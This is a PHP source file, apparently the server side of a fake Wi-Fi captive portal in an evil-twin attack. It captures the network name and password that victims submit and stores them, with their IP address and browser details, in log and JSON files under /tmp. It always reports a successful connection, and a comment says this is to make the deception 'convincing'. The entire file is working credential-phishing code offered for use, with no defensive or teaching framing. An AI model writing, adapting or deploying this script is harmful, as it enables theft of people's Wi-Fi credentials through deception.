<?php
/**
 * Credential capture script for captive portal
 * Saves submitted credentials and returns response
 */

// Set response header
header('Content-Type: application/json');

// Get submitted data
$ssid = isset($_POST['ssid']) ? $_POST['ssid'] : '';
$password = isset($_POST['password']) ? $_POST['password'] : '';
$remember = isset($_POST['remember']) ? $_POST['remember'] : '0';
$user_agent = isset($_POST['user_agent']) ? $_POST['user_agent'] : '';
$timestamp = isset($_POST['timestamp']) ? $_POST['timestamp'] : date('Y-m-d H:i:s');

// Get client IP
$client_ip = $_SERVER['REMOTE_ADDR'];

// Log file path
$log_file = '/tmp/wpass_credentials.log';

// Prepare log entry
$log_entry = "\n" . str_repeat("=", 60) . "\n";
$log_entry .= "[CREDENTIAL CAPTURED]\n";
$log_entry .= "Timestamp: " . $timestamp . "\n";
$log_entry .= "Client IP: " . $client_ip . "\n";
$log_entry .= "SSID: " . $ssid . "\n";
$log_entry .= "Password: " . $password . "\n";
$log_entry .= "Remember: " . ($remember == '1' ? 'Yes' : 'No') . "\n";
$log_entry .= "User Agent: " . $user_agent . "\n";
$log_entry .= str_repeat("=", 60) . "\n";

// Write to log file
file_put_contents($log_file, $log_entry, FILE_APPEND);

// Also write to a JSON file for easier parsing
$json_file = '/tmp/wpass_credentials.json';
$credentials = [];

// Read existing credentials if file exists
if (file_exists($json_file)) {
    $json_content = file_get_contents($json_file);
    $credentials = json_decode($json_content, true);
    if (!is_array($credentials)) {
        $credentials = [];
    }
}

// Add new credential
$credentials[] = [
    'timestamp' => $timestamp,
    'client_ip' => $client_ip,
    'ssid' => $ssid,
    'password' => $password,
    'remember' => $remember == '1',
    'user_agent' => $user_agent
];

// Write back to JSON file
file_put_contents($json_file, json_encode($credentials, JSON_PRETTY_PRINT));

// Simulate processing delay
sleep(2);

// Always return success to make it convincing
// In a real scenario, you might want to verify the password
$response = [
    'success' => true,
    'message' => 'Connection successful'
];

echo json_encode($response);
?>
